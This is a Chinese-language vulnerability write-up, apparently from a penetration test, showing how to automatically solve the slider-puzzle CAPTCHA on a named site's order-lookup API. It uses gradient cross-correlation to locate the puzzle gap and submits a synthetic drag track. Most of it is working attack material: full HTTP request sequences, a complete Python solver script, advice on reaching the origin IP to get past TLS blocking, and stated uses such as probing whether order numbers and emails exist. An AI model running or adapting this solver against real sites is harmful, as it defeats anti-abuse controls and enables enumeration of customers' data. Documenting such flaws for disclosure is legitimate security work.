# yxab.cn /api/lookup 滑块拼图验证码自动求解（梯度互相关 + 合成轨迹 → captchaPass）

## 一句话

匿名会话即可取到 300x150 背景图 + 52x52 带 alpha 的拼图块（base64 PNG，**无切割遮罩 / 噪点 / 旋转**），且响应同时给出 `boardWidth/boardHeight/pieceSize/pieceTop` 几何参数。用灰度梯度 `|gx|+|gy|` 配合 `alpha>60` 掩膜的归一化互相关在整图求峰值即可精确定位缺口 x（峰值 y 与 `pieceTop` 一致）。再用 ease-out 曲线合成 20~30 点 `{t,x}` 轨迹提交 `/api/lookup/captcha/check`：服务端只校验「坐标正确 + 轨迹数组非空」，**不校验时长 / 加速度 / 抖动 / 指针事件**，机器轨迹一次换出 `captchaPass`。

## 前置条件

- 零账号：匿名会话即可（`GET /api/session` 返回 `user:null`）；
- python3 + Pillow + numpy（可选 requests）；
- 同源头必须齐全：`Origin: https://<domain>`、`Referer: https://<domain>/lookup`；POST 另需 `X-CSRF-Token`（取自 `/api/session`），否则返回
  `403 {"ok":false,"error":"请求来源不允许","code":"forbidden"}`；
- 通道：本实例直连域名 443 TLS 被断（`alert 562 decode error` / `unexpected eof`），http 80 返回 `msg: <domain>:80 is ban`；改用
  `https://<origin_ip>` + 显式 `Host: <domain>` 稳定 200。requests 侧即 URL 写 IP、headers 里写 Host，并 `trust_env=False`、`verify=False`。

## 复现步骤

### 0) 取会话与 CSRF

```http
GET /api/session HTTP/1.1
Host: <domain>
Origin: https://<domain>
Referer: https://<domain>/lookup
```

```json
200 {"ok":true,"data":{"csrf":"<REDACTED_32B62>","user":null}}
Set-Cookie: shop_session=<REDACTED>; HttpOnly
```

### 1) 取挑战素材

```http
POST /api/lookup/captcha HTTP/1.1
Host: <domain>
Origin: https://<domain>
Referer: https://<domain>/lookup
Content-Type: application/json
X-CSRF-Token: <csrf>
Cookie: shop_session=<...>

{"purpose":"query"}
```

```json
200 {"ok":true,"data":{
  "challengeId":"<32hex>",
  "boardWidth":300,"boardHeight":150,
  "pieceSize":52,"pieceTop":67,
  "background":"data:image/png;base64,...",
  "piece":"data:image/png;base64,..."}}
```

判据：`piece` 是 52x52 **带 alpha 的完整拼图块**（不是被切碎/加噪的碎片），`background` 是完整 300x150 原图。

### 2) 本地求缺口 x

用梯度而非原始像素（背景同色纹理多，RGB 直配会掉分）：

- 背景 `bg` → 灰度 → `|gx|+|gy|`；
- 拼图 `piece` → 灰度 → 同上取梯度，再乘 `alpha>60` 掩膜；
- 在 `boardWidth x boardHeight` 上逐位置做掩膜归一化互相关，取峰值 `(corr, x, y)`；
- 默认把 y 限定为接口给的 `pieceTop`（快且稳），`--full-scan` 时做整图 y 搜索。

### 3) 合成轨迹并提交

```http
POST /api/lookup/captcha/check HTTP/1.1
Host: <domain>
Origin: https://<domain>
Referer: https://<domain>/lookup
Content-Type: application/json
X-CSRF-Token: <csrf>
Cookie: shop_session=<...>

{"challengeId":"<32hex>","slideX":173,
 "track":[{"t":1797000000000,"x":0},{"t":1797000000090,"x":38},{"t":1797000000180,"x":71},"... 共20~30点 ease-out ..."],
 "slideX_end":173}
```

```json
200 {"ok":true,"data":{"captchaPass":"<REDACTED_32A-Z0-9>"}}
```

轨迹生成：`x_i = round(x_end * (1-(1-p)^3))`，`p=i/n`，`t_i = now_ms + dur*p`，末点强制等于 `x_end`，`slideX_end` 与 `slideX` 一致。

### 4) 使用 captchaPass 进入业务逻辑

```http
POST /api/lookup HTTP/1.1
Host: <domain>
Origin: https://<domain>
Referer: https://<domain>/lookup
Content-Type: application/json
X-CSRF-Token: <csrf>
Cookie: shop_session=<...>

{"keyword":"test@example.com","captchaPass":"<captchaPass>"}
```

```json
502 {"ok":false,"error":"未找到相关订单","code":"upstream_rejected"}
```

判据：**不再返回 `captcha_required` / 403**，而是进入业务查询（此处为未命中订单）。即验证者可无限循环「取图 → 求解 → 换 pass → 查询」。

## 参考脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
<x> 平台 /api/lookup 滑块拼图自动求解 -> captchaPass -> 订单查询
依赖: pip install pillow numpy requests
用法: python3 yxab_lookup_captcha_solver.py --ip <origin_ip> --domain <domain> --keyword test@example.com
注意: 仅用于授权范围内的验证；串行低频。
"""
import argparse, base64, io, time, warnings

import numpy as np
import requests
from PIL import Image

warnings.filterwarnings("ignore")


def decode_data_url(d: str) -> Image.Image:
    return Image.open(io.BytesIO(base64.b64decode(d.split(",", 1)[1])))


def _grad(a: np.ndarray) -> np.ndarray:
    """简单中心差分梯度: |gx| + |gy|"""
    gx = np.zeros_like(a)
    gy = np.zeros_like(a)
    gx[:, 1:-1] = a[:, 2:] - a[:, :-2]
    gy[1:-1, :] = a[2:, :] - a[:-2, :]
    return np.abs(gx) + np.abs(gy)


def locate(bg: Image.Image, piece: Image.Image, board_w: int, board_h: int, piece_top=None):
    """返回 (corr, x, y)"""
    bg_g = _grad(np.asarray(bg.convert("L"), dtype=np.float32))

    pa = np.asarray(piece.convert("RGBA"), dtype=np.float32)
    mask = pa[:, :, 3] > 60
    if not mask.any():
        raise RuntimeError("piece alpha 全空，素材异常")

    t = _grad(pa[:, :, :3].mean(axis=2))
    t = np.where(mask, t, 0.0)
    t = t - t[mask].mean()
    ph, pw = t.shape
    tmask = t[mask]
    t_energy = float((tmask * tmask).sum())

    ys = [piece_top] if piece_top is not None else range(0, board_h - ph + 1)
    best = (-2.0, -1, -1)
    for y in ys:
        band = bg_g[y:y + ph]
        for x in range(0, board_w - pw + 1):
            win = band[:, x:x + pw]
            v = win[mask]
            v = v - v.mean()
            den = np.sqrt(float((v * v).sum()) * t_energy)
            if den <= 1e-6:
                continue
            c = float((v * tmask).sum() / den)
            if c > best[0]:
                best = (c, x, y)
    return best


def make_track(x_end: int, n: int = 26, dur_ms: int = 1100):
    t0 = int(time.time() * 1000)
    track = []
    for i in range(n + 1):
        p = i / n
        eased = 1 - (1 - p) ** 3          # ease-out cubic
        x = int(round(x_end * eased))
        if i == n:
            x = x_end
        track.append({"t": t0 + int(dur_ms * p), "x": x})
    return track


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--ip", required=True, help="源站 IP")
    ap.add_argument("--domain", required=True, help="Host / Origin 域名")
    ap.add_argument("--keyword", default="test@example.com", help="订单号或邮箱")
    ap.add_argument("--full-scan", action="store_true", help="整图搜索 y（慢）")
    args = ap.parse_args()

    base = f"https://{args.ip}"
    H = {
        "Host": args.domain,
        "Origin": f"https://{args.domain}",
        "Referer": f"https://{args.domain}/lookup",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    }
    s = requests.Session()
    s.trust_env = False       # 不走代理
    s.verify = False

    # 0) 会话 + CSRF
    r = s.get(f"{base}/api/session", headers=H, timeout=15)
    csrf = r.json()["data"]["csrf"]
    H["X-CSRF-Token"] = csrf
    print("[0] session", r.status_code, "csrf_len", len(csrf))

    # 1) 取挑战
    r = s.post(f"{base}/api/lookup/captcha", headers=H,
               json={"purpose": "query"}, timeout=15)
    d = r.json()["data"]
    bg = decode_data_url(d["background"])
    piece = decode_data_url(d["piece"])
    print("[1] challenge", d["challengeId"], bg.size, piece.size,
          "pieceTop=", d.get("pieceTop"))

    # 2) 求解
    piece_top = None if args.full_scan else d.get("pieceTop")
    corr, x, y = locate(bg, piece, d["boardWidth"], d["boardHeight"], piece_top)
    print(f"[2] SOLVE corr={corr:.4f} x={x} y={y} pieceTop={d.get('pieceTop')}")

    # 3) 合成轨迹并提交
    track = make_track(x)
    r = s.post(f"{base}/api/lookup/captcha/check", headers=H,
               json={"challengeId": d["challengeId"], "slideX": x,
                     "track": track, "slideX_end": x}, timeout=15)
    print("[3] CHECK", r.status_code, r.text[:200])
    pass_tok = r.json()["data"]["captchaPass"]

    # 4) 使用 pass
    r = s.post(f"{base}/api/lookup", headers=H,
               json={"keyword": args.keyword, "captchaPass": pass_tok}, timeout=15)
    print("[4] LOOKUP", r.status_code, r.text[:300])


if __name__ == "__main__":
    main()
```

## 判据

1. `/api/lookup/captcha` 零凭据返回可解码的**完整**背景图 + 带 alpha 拼图块，并连带下发 `boardWidth/boardHeight/pieceSize/pieceTop`；
2. 梯度互相关峰值位置可信：**峰值 y 与接口返回的 `pieceTop` 完全一致**，且 corr 明显高于次优（本实例 0.49 量级即已可用，因为模板是原图裁剪、无扰动）；
3. 机器合成轨迹提交后返回 `200 + data.captchaPass`；
4. 拿 pass 调 `/api/lookup` **不再返回 captcha 相关错误**，而是返回业务结果（本例 `502 未找到相关订单`）；
5. 正向通过 vs 反向失败的对照：坐标对 → 通过；坐标偏 +40 → `502 验证未通过`；`track:[]` → `400 滑块操作数据不正确`。说明服务端校验了「坐标 + 轨迹非空」，**唯独没有校验行为合理性**。

## 阴性边界（别误读）

以下三条均实测证否，**令牌本身没问题，问题在“令牌太好拿”**：

- `captchaPass` 单次使用：第二次使用 → `403 验证已失效`；
- `captchaPass` 绑定 `shop_session`：换会话使用 → `403`；
- 随机 32hex 或空串 → `403`。

即这是「合法令牌的自动化生产」问题，不是令牌校验缺陷。

## 失败时的常见原因

1. **直连域名 443**：TLS 被断（`alert 562` / `unexpected eof`），http 80 直接 ban 页 → 必须用 `https://<origin_ip>` + `Host: <domain>` 通道；走平台 mitm 代理同样会被断。
2. **POST 缺 `Origin`/`Referer`/`X-CSRF-Token`**：`403 请求来源不允许`；CSRF 必须来自本次会话的 `/api/session`。
3. **用 RGB 原值而非灰度梯度 + alpha 掩膜**：背景有同色纹理时相关分会糊成一片；必须 `mask = alpha>60`，并对模板去均值。
4. **全图 argmax 而不限定 `pieceTop` 行**：背景重复纹理可能错位；优先用接口给的 `pieceTop`，必要时再 `--full-scan` 复核。
5. **`slideX_end` 与 `slideX` 不一致 / 轨迹末点不等于 `slideX`**：被拒。
6. **`challengeId` 过期或已被消费**：重新取一次挑战（每轮查询都必须新取）。
7. **复用旧 `captchaPass`**：单次 + 会话绑定，必然 403。

## 影响面与边界

- 反自动化控制（滑块）被降级为零成本：可无限循环「取图 → 求解 → 换 pass → `/api/lookup` 查询」，直接支撑对**订单号 / 邮箱的存在性探测**及后续访问控制验证尝试；
- 同一套「梯度互相关定位 + ease-out 轨迹」打法可平移到任何**下发完整原图且不校验轨迹物理合理性**的滑块实现（对照参见无鉴权下发原图类案例，如 Cardora AI 的 `captchaPosition/captchaDuration/captchaTrack` 单接口变体）；
- 本条目仅验证到「自动化通过 + 进入业务查询」这一步，未遍历订单、未触碰他人数据与资金。